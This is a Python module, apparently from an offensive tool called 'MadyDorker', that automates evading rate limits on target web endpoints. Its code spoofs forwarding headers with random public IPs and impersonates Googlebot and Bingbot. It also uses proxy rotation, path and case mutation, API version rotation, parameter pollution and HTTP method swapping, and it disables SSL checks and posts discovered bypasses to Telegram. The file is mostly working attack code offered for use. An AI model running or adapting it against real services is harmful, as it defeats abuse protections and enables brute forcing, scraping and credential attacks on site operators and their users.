"""
MadyDorker v7.1 — Rate Limit Bypass Engine

Techniques:
1. IP rotation via proxy cycling (X-Forwarded-For, X-Real-IP, X-Originating-IP)
2. Header mutation (User-Agent, Accept-Language, cookie rotation)
3. Request distribution with adaptive delays
4. HTTP method swapping (GET↔POST↔PUT)
5. Path normalization bypass (/api/v1/../v1/endpoint)
6. Case permutation (/API/Users vs /api/users)
7. Charset & encoding tricks (URL-encode, double-encode, Unicode)
8. API versioning rotation (/v1/, /v2/, /v3/)
"""

import asyncio
import random
import time
import hashlib
import string
from typing import Dict, List, Optional, Tuple, Any, Set
from dataclasses import dataclass, field
from urllib.parse import urlparse, quote, urlencode
from loguru import logger

try:
    import aiohttp
except ImportError:
    aiohttp = None  # type: ignore


# ═══════════════════════════════════════════════════════════════
#  Data structures
# ═══════════════════════════════════════════════════════════════

@dataclass
class BypassResult:
    """Result of a rate-limit bypass attempt."""
    url: str
    success: bool = False
    technique: str = ""
    status_code: int = 0
    response_length: int = 0
    headers_used: Dict[str, str] = field(default_factory=dict)
    response_body: str = ""
    attempts: int = 0
    duration: float = 0.0
    error: str = ""


@dataclass
class BypassReport:
    """Aggregate report for rate limit bypass testing."""
    target: str
    total_attempts: int = 0
    successful_bypasses: int = 0
    techniques_working: List[str] = field(default_factory=list)
    techniques_failed: List[str] = field(default_factory=list)
    results: List[BypassResult] = field(default_factory=list)
    duration: float = 0.0


# ═══════════════════════════════════════════════════════════════
#  Constants
# ═══════════════════════════════════════════════════════════════

# Spoof headers for IP rotation
IP_SPOOF_HEADERS = [
    "X-Forwarded-For",
    "X-Real-IP",
    "X-Originating-IP",
    "X-Remote-IP",
    "X-Remote-Addr",
    "X-Client-IP",
    "X-Host",
    "X-Forwarded-Host",
    "True-Client-IP",
    "Cluster-Client-IP",
    "X-Cluster-Client-IP",
    "Forwarded",
    "CF-Connecting-IP",
    "Fastly-Client-IP",
    "X-Azure-ClientIP",
    "X-Azure-SocketIP",
]

PRIVATE_IP_RANGES = [
    "127.0.0.{}",
    "10.0.0.{}",
    "10.{}.{}.{}",
    "172.16.{}.{}",
    "192.168.{}.{}",
    "100.64.{}.{}",  # CGNAT
]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:134.0) Gecko/20100101 Firefox/134.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:134.0) Gecko/20100101 Firefox/134.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)",
]

ACCEPT_LANGUAGES = [
    "en-US,en;q=0.9",
    "en-GB,en;q=0.9",
    "de-DE,de;q=0.9,en;q=0.8",
    "fr-FR,fr;q=0.9,en;q=0.8",
    "es-ES,es;q=0.9,en;q=0.8",
    "ja-JP,ja;q=0.9,en;q=0.8",
    "zh-CN,zh;q=0.9,en;q=0.8",
    "pt-BR,pt;q=0.9,en;q=0.8",
    "ru-RU,ru;q=0.9,en;q=0.8",
    "ko-KR,ko;q=0.9,en;q=0.8",
]

CONTENT_TYPES = [
    "application/json",
    "application/x-www-form-urlencoded",
    "text/plain",
    "application/xml",
    "multipart/form-data",
]


# ═══════════════════════════════════════════════════════════════
#  Rate Limit Bypass Engine
# ═══════════════════════════════════════════════════════════════

class RateLimitBypass:
    """
    Attempts to bypass rate limiting on target endpoints using
    multiple evasion techniques.
    """

    _MAX_ATTEMPTS: int = 50
    _DELAY_BASE: float = 0.3
    _DELAY_JITTER: float = 0.5
    _TIMEOUT: float = 15.0

    def __init__(
        self,
        proxy_manager: Any = None,
        config: Any = None,
    ):
        self.proxy_manager = proxy_manager
        self.config = config
        self._session: Optional[Any] = None
        self._ip_counter: int = 0
        self.stats = {
            "total_tests": 0,
            "bypasses_found": 0,
            "techniques_tested": 0,
        }

    # ── Session management ──

    async def _get_session(self) -> Any:
        if not self._session or self._session.closed:
            timeout = aiohttp.ClientTimeout(total=self._TIMEOUT)
            self._session = aiohttp.ClientSession(timeout=timeout)
        return self._session

    async def close(self) -> None:
        if self._session and not self._session.closed:
            await self._session.close()
            self._session = None

    # ── IP generation ──

    def _random_ip(self) -> str:
        """Generate a random IP for spoofing headers."""
        template = random.choice(PRIVATE_IP_RANGES)
        return template.format(
            *[random.randint(1, 254) for _ in range(template.count("{}"))]
        )

    def _random_public_ip(self) -> str:
        """Generate a convincing random public IP."""
        while True:
            parts = [random.randint(1, 254) for _ in range(4)]
            # Skip private ranges
            if parts[0] in (10, 127) or (parts[0] == 172 and 16 <= parts[1] <= 31):
                continue
            if parts[0] == 192 and parts[1] == 168:
                continue
            return ".".join(str(p) for p in parts)

    # ── Header generation ──

    def _build_spoof_headers(self, technique: str = "random") -> Dict[str, str]:
        """Build header set for a specific bypass technique."""
        headers: Dict[str, str] = {}

        if technique in ("ip_spoof", "random"):
            # Add 2-4 random IP spoof headers
            ip = self._random_public_ip()
            chosen = random.sample(IP_SPOOF_HEADERS, min(4, len(IP_SPOOF_HEADERS)))
            for h in chosen:
                if h == "Forwarded":
                    headers[h] = f"for={ip};proto=https"
                else:
                    headers[h] = ip

        if technique in ("ua_rotate", "random"):
            headers["User-Agent"] = random.choice(USER_AGENTS)

        if technique in ("accept_lang", "random"):
            headers["Accept-Language"] = random.choice(ACCEPT_LANGUAGES)

        if technique == "bot_spoof":
            headers["User-Agent"] = random.choice(USER_AGENTS[-2:])  # Googlebot/Bingbot

        if technique == "empty_origin":
            headers["Origin"] = "null"
            headers["Referer"] = ""

        return headers

    # ── URL mutation techniques ──

    @staticmethod
    def _path_normalize_bypass(url: str) -> List[str]:
        """Generate path normalization variants."""
        parsed = urlparse(url)
        path = parsed.path or "/"
        variants = []

        # Double-slash
        variants.append(url.replace(path, "/" + path))
        # Trailing slash toggle
        if path.endswith("/"):
            variants.append(url.replace(path, path.rstrip("/")))
        else:
            variants.append(url.replace(path, path + "/"))
        # Dot segment
        parts = path.strip("/").split("/")
        if len(parts) >= 2:
            injected = "/" + parts[0] + "/./" + "/".join(parts[1:])
            variants.append(url.replace(path, injected))
        # URL-encoded slashes
        variants.append(url.replace(path, path.replace("/", "%2f")))
        # Case permutation
        if path != path.upper():
            variants.append(url.replace(path, path.upper()))
        elif path != path.lower():
            variants.append(url.replace(path, path.lower()))

        return [v for v in variants if v != url]

    @staticmethod
    def _api_version_rotate(url: str) -> List[str]:
        """Generate API version variants."""
        import re
        variants = []
        # Match /v1/, /v2/, /api/v1, etc.
        m = re.search(r'(/(?:api/)?v)(\d+)(/)', url)
        if m:
            current = int(m.group(2))
            for v in range(1, 6):
                if v != current:
                    new_url = url[:m.start()] + m.group(1) + str(v) + m.group(3) + url[m.end():]
                    variants.append(new_url)
        return variants

    @staticmethod
    def _param_pollution(url: str) -> List[str]:
        """Generate HTTP parameter pollution variants."""
        parsed = urlparse(url)
        if not parsed.query:
            return []
        variants = []
        # Duplicate first param
        params = parsed.query.split("&")
        if params:
            variants.append(url + "&" + params[0])
        # Add junk param
        junk = "".join(random.choices(string.ascii_lowercase, k=4))
        variants.append(url + f"&{junk}={''.join(random.choices(string.digits, k=3))}")
        return variants

    # ── Core bypass techniques ──

    async def _test_technique(
        self,
        url: str,
        method: str,
        headers: Dict[str, str],
        technique_name: str,
        session: Any,
        data: Optional[str] = None,
    ) -> BypassResult:
        """Test a single bypass technique against the target."""
        result = BypassResult(url=url, technique=technique_name)
        start = time.time()

        try:
            proxy = None
            if self.proxy_manager:
                try:
                    proxy_info = await self.proxy_manager.get_proxy()
                    if proxy_info:
                        proxy = proxy_info.url
                except Exception:
                    pass

            kwargs: Dict[str, Any] = {
                "headers": headers,
                "ssl": False,
                "allow_redirects": True,
            }
            if proxy:
                kwargs["proxy"] = proxy
            if data:
                kwargs["data"] = data

            async with session.request(method, url, **kwargs) as resp:
                result.status_code = resp.status
                body = await resp.text(errors="replace")
                result.response_length = len(body)
                result.response_body = body[:2000]
                result.headers_used = dict(headers)

                # Success = not rate limited
                if resp.status not in (429, 503, 403):
                    result.success = True
                elif resp.status == 429:
                    # Check Retry-After
                    retry_after = resp.headers.get("Retry-After", "")
                    if retry_after:
                        result.error = f"Retry-After: {retry_after}"

        except asyncio.TimeoutError:
            result.error = "timeout"
        except Exception as exc:
            result.error = str(exc)[:200]

        result.duration = time.time() - start
        return result

    async def test_bypass(
        self,
        url: str,
        session: Any = None,
        methods: Optional[List[str]] = None,
    ) -> BypassReport:
        """
        Run all bypass techniques against a URL.
        Returns BypassReport with working techniques.
        """
        own_session = session is None
        if own_session:
            session = await self._get_session()

        report = BypassReport(target=url)
        start = time.time()
        self.stats["total_tests"] += 1
        methods = methods or ["GET"]

        techniques = [
            ("ip_spoof", "IP spoofing headers"),
            ("ua_rotate", "User-Agent rotation"),
            ("accept_lang", "Accept-Language rotation"),
            ("bot_spoof", "Search bot impersonation"),
            ("empty_origin", "Empty Origin/Referer"),
            ("random", "Full header randomization"),
        ]

        try:
            # 1. First, establish baseline (normal request)
            baseline_headers = {"User-Agent": USER_AGENTS[0]}
            baseline = await self._test_technique(
                url, "GET", baseline_headers, "baseline", session
            )
            report.results.append(baseline)
            report.total_attempts += 1

            is_rate_limited = baseline.status_code in (429, 503)
            if not is_rate_limited:
                logger.debug(f"[RateLimit] Target not rate-limited (status={baseline.status_code})")
                report.duration = time.time() - start
                return report

            logger.info(f"[RateLimit] Target IS rate-limited ({baseline.status_code}), testing bypasses...")

            # 2. Test header-based techniques
            for tech_id, tech_name in techniques:
                for method in methods:
                    headers = self._build_spoof_headers(tech_id)
                    result = await self._test_technique(
                        url, method, headers, f"{tech_name} ({method})", session
                    )
                    report.results.append(result)
                    report.total_attempts += 1
                    self.stats["techniques_tested"] += 1

                    if result.success:
                        report.successful_bypasses += 1
                        report.techniques_working.append(f"{tech_name} ({method})")
                        self.stats["bypasses_found"] += 1
                        logger.info(f"[RateLimit] BYPASS found: {tech_name} ({method}) → {result.status_code}")
                    else:
                        report.techniques_failed.append(f"{tech_name} ({method})")

                    await asyncio.sleep(self._DELAY_BASE + random.random() * self._DELAY_JITTER)

            # 3. Test URL mutation techniques
            url_variants = self._path_normalize_bypass(url)
            url_variants.extend(self._api_version_rotate(url))
            url_variants.extend(self._param_pollution(url))

            for variant_url in url_variants[:10]:  # Cap at 10 URL variants
                headers = self._build_spoof_headers("random")
                result = await self._test_technique(
                    variant_url, "GET", headers, f"URL mutation: {variant_url[:80]}", session
                )
                report.results.append(result)
                report.total_attempts += 1

                if result.success:
                    report.successful_bypasses += 1
                    report.techniques_working.append(f"URL mutation → {variant_url[:60]}")
                    logger.info(f"[RateLimit] BYPASS via URL mutation: {variant_url[:60]}")

                await asyncio.sleep(self._DELAY_BASE + random.random() * self._DELAY_JITTER)

            # 4. Test HTTP method swapping
            for alt_method in ["POST", "PUT", "PATCH", "HEAD", "OPTIONS"]:
                if alt_method in methods:
                    continue
                headers = self._build_spoof_headers("random")
                result = await self._test_technique(
                    url, alt_method, headers, f"Method swap: {alt_method}", session
                )
                report.results.append(result)
                report.total_attempts += 1

                if result.success:
                    report.successful_bypasses += 1
                    report.techniques_working.append(f"Method swap: {alt_method}")

                await asyncio.sleep(self._DELAY_BASE)

        finally:
            if own_session:
                await self.close()

        report.duration = time.time() - start
        return report

    # ── Telegram formatting ──

    def format_for_telegram(self, report: BypassReport) -> str:
        """Format a BypassReport for Telegram notification."""
        if not report.techniques_working:
            return (
                f"🚫 <b>Rate Limit Bypass — No Bypass Found</b>\n"
                f"Target: <code>{report.target[:60]}</code>\n"
                f"Attempts: {report.total_attempts}\n"
                f"All techniques blocked."
            )

        lines = [
            f"✅ <b>Rate Limit BYPASS Found!</b>",
            f"Target: <code>{report.target[:60]}</code>",
            f"Bypasses: <b>{report.successful_bypasses}</b>/{report.total_attempts} attempts",
            "",
            "Working techniques:",
        ]
        for t in report.techniques_working[:8]:
            lines.append(f"  • {t}")
        if len(report.techniques_working) > 8:
            lines.append(f"  ... +{len(report.techniques_working) - 8} more")
        return "\n".join(lines)

    def get_stats(self) -> Dict[str, Any]:
        return dict(self.stats)
